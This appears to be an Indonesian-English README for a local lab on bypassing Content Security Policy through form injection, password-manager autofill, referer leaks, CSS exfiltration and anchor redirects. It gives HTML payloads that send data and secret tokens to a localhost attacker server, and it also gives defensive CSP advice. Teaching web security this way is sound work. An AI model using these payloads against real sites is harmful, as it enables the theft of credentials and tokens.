# CSP Bypass Lab Environment

Praktikum hands-on untuk memahami cara bypass Content Security Policy (CSP) yang masih efektif di 2025.

⚠️ **LEGAL DISCLAIMER**: Lab ini HANYA untuk pembelajaran security testing di environment lokal Anda sendiri. Menggunakan teknik ini tanpa izin adalah ILEGAL.

---

## 📋 Prerequisites

- Node.js (v14 atau lebih baru)
- NPM
- VSCode (recommended)
- Terminal/Command Prompt

---

## 🚀 Quick Start

### 1. Setup Struktur Folder
```bash
mkdir csp-bypass-lab && cd csp-bypass-lab
```

### 2. Buat Folder untuk Setiap Lab
```bash
mkdir lab1-form-injection
mkdir lab2-password-hijack
mkdir lab3-referer-leak
mkdir lab4-css-exfiltration
mkdir lab5-anchor-redirect
mkdir attacker-server
```

### 3. Copy Files
Copy semua `server.js` dan `package.json` ke folder masing-masing sesuai nama lab.

### 4. Install Dependencies
```bash
# Install di semua folder sekaligus
for d in */; do (cd "$d" && npm install); done

# Atau manual satu per satu:
cd lab1-form-injection && npm install
cd ../lab2-password-hijack && npm install
cd ../lab3-referer-leak && npm install
cd ../lab4-css-exfiltration && npm install
cd ../lab5-anchor-redirect && npm install
cd ../attacker-server && npm install
```

### 5. Start Servers
**Terminal 1** - Attacker Server (HARUS jalan dulu):
```bash
cd attacker-server
npm start
```

**Terminal 2** - Pilih Lab yang Mau Ditest:
```bash
cd lab1-form-injection
npm start
```

---

## 🎯 Lab Descriptions

### Lab 1: Form Injection (Port 3001)
**CSP**: `default-src 'self'; script-src 'none'`
**Vulnerability**: `form-action` directive tidak didefinisikan
**Impact**: Form dapat submit ke external domain
**User Interaction**: 1 click required

### Lab 2: Password Manager Hijack (Port 3002)
**CSP**: `default-src 'self'; script-src 'none'; form-action 'self'`
**Vulnerability**: Password manager ignore `autocomplete="off"`
**Impact**: Credential theft via auto-fill
**User Interaction**: 1 click required

### Lab 3: Referer Leak ⚠️ MOST DANGEROUS (Port 3003)
**CSP**: `default-src 'self'; script-src 'none'; form-action 'self'; img-src *`
**Vulnerability**: `referrerpolicy='unsafe-url'` leak full URL
**Impact**: Token, session ID, secrets exposed
**User Interaction**: NONE! (automatic)

### Lab 4: CSS Exfiltration (Port 3004)
**CSP**: `style-src 'unsafe-inline'` (very common!)
**Vulnerability**: CSS attribute selectors extract data
**Impact**: CSRF token, hidden input values leaked
**User Interaction**: NONE!

### Lab 5: Anchor Redirect (Port 3005)
**CSP**: `form-action 'none'`
**Vulnerability**: Anchor tags CANNOT be blocked by CSP
**Impact**: Phishing, redirect to malicious site
**User Interaction**: 1 click required

---

## 🧪 Testing Each Lab

### Test Lab 1
```bash
# 1. Start attacker server (port 8080)
# 2. Start lab1 (port 3001)
# 3. Open: http://localhost:3001
# 4. Paste payload di search box
```

**Payload**:
```html
<form action="http://localhost:8080/steal"><input type="hidden" name="data" value="pwned"><input type="submit" style="position:absolute;width:100%;height:100%;opacity:0.01;cursor:pointer;top:0;left:0"></form>
```

**Expected Result**: Klik anywhere → data sent to attacker server

---

### Test Lab 3 (Paling Mudah & Berbahaya)
```bash
# 1. Start attacker server
# 2. Start lab3
# 3. Open: http://localhost:3003?secret=ADMIN_TOKEN_12345
# 4. Paste payload
```

**Payload**:
```html
<img src="http://localhost:8080/leak" referrerpolicy="unsafe-url">
```

**Expected Result**: INSTANT leak! Check attacker terminal - full URL exposed

---

## 🔍 VSCode Setup

### Recommended Extensions
1. **Thunder Client** - Test HTTP requests
2. **Live Server** - Auto reload
3. **Error Lens** - Inline error display
4. **Path Intellisense** - File path autocomplete

### VSCode Workspace Settings
Buat file `.vscode/settings.json`:
```json
{
  "terminal.integrated.defaultProfile.windows": "Command Prompt",
  "files.autoSave": "onFocusChange",
  "editor.wordWrap": "on"
}
```

### VSCode Tasks (Optional)
Buat `.vscode/tasks.json` untuk quick start:
```json
{
  "version": "2.0.0",
  "tasks": [
    {
      "label": "Start Attacker Server",
      "type": "shell",
      "command": "cd attacker-server && npm start",
      "problemMatcher": []
    },
    {
      "label": "Start Lab 3",
      "type": "shell",
      "command": "cd lab3-referer-leak && npm start",
      "problemMatcher": []
    }
  ]
}
```

Run via: `Terminal → Run Task`

---

## 🐛 Troubleshooting

### Port Already in Use
```bash
# Windows
netstat -ano | findstr :3001
taskkill /PID <PID> /F

# Linux/Mac
lsof -ti:3001 | xargs kill -9
```

### Attacker Server Not Receiving Data
1. **Check attacker server is running**: `http://localhost:8080`
2. **Check browser console** for CSP errors
3. **Check Network tab** - request mungkin di-block
4. **Verify payload syntax** - pastikan tidak ada typo

### CSP Blocking Requests
Ini NORMAL! Tujuan lab adalah bypass CSP. Check:
1. **CSP header** di Response Headers
2. **Payload sesuai** dengan teknik yang ditest
3. **Port attacker** correct (8080)

### Browser Cache Issues
```
Hard refresh: Ctrl + Shift + R (Windows/Linux)
              Cmd + Shift + R (Mac)
```

---

## 📊 Effectiveness Ranking

1. 🥇 **Lab 3 (Referer Leak)** - NO user interaction, instant leak
2. 🥈 **Lab 4 (CSS Exfil)** - NO user interaction, universal
3. 🥉 **Lab 1 (Form Injection)** - 1 click, very common vulnerability
4. **Lab 2 (Password Hijack)** - 1 click, depends on password manager
5. **Lab 5 (Anchor Redirect)** - 1 click, cannot be blocked

---

## 🛡️ Defense Recommendations

### Proper CSP Configuration
```
Content-Security-Policy: 
  default-src 'self';
  script-src 'self' 'nonce-{random}';
  style-src 'self' 'nonce-{random}';
  img-src 'self';
  font-src 'self';
  connect-src 'self';
  form-action 'self';
  frame-ancestors 'none';
  base-uri 'self';
  object-src 'none';
  
Referrer-Policy: no-referrer
X-Content-Type-Options: nosniff
X-Frame-Options: DENY
```

### Input Validation
- **Never trust user input**
- **HTML encode output**: `< > " ' &`
- **Use template engines** with auto-escaping
- **Validate on server-side** (tidak cukup client-side)

### Additional Layers
- **SameSite cookies**: `SameSite=Strict`
- **CSRF tokens** di semua forms
- **Rate limiting** untuk prevent brute force
- **WAF** untuk detect attack patterns

---

## 📚 Resources

### Official Docs
- [MDN CSP Guide](https://developer.mozilla.org/en-US/docs/Web/HTTP/CSP)
- [OWASP CSP Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Content_Security_Policy_Cheat_Sheet.html)

### Research Papers
- Original PDF: nzt-48.org
- Michal Zalewski: "Postcards from the post-XSS world" (2011)

### Testing Platforms
- PortSwigger Web Security Academy
- HackTheBox
- DVWA (Damn Vulnerable Web Application)

---

## 📝 Learning Path

1. ✅ **Setup lab environment** (Anda di sini)
2. ✅ **Test Lab 3** (paling mudah, instant result)
3. ✅ **Test Lab 4** (CSS exfiltration)
4. ✅ **Test Lab 1** (form injection)
5. ✅ **Test Lab 2 & 5** (complete understanding)
6. 🎯 **Practice defensive coding**
7. 🎯 **Hunt bugs in bug bounty programs**

---

## ⚖️ Responsible Disclosure

Jika menemukan vulnerability di production:
1. **JANGAN exploit** lebih lanjut
2. **Document** finding dengan PoC
3. **Report** ke security team
4. **Wait** untuk response sebelum public disclosure

---

## 🤝 Contributing

Lab ini open for improvements! Suggestions:
- Tambahkan lab untuk teknik bypass lain
- Improve UI/UX
- Add automated testing
- Better documentation

---

## 📧 Support

Untuk pertanyaan tentang security testing, refer to:
- OWASP community
- Security Stack Exchange
- Bug bounty forums (HackerOne, Bugcrowd)

**Happy Learning & Stay Ethical! 🔒**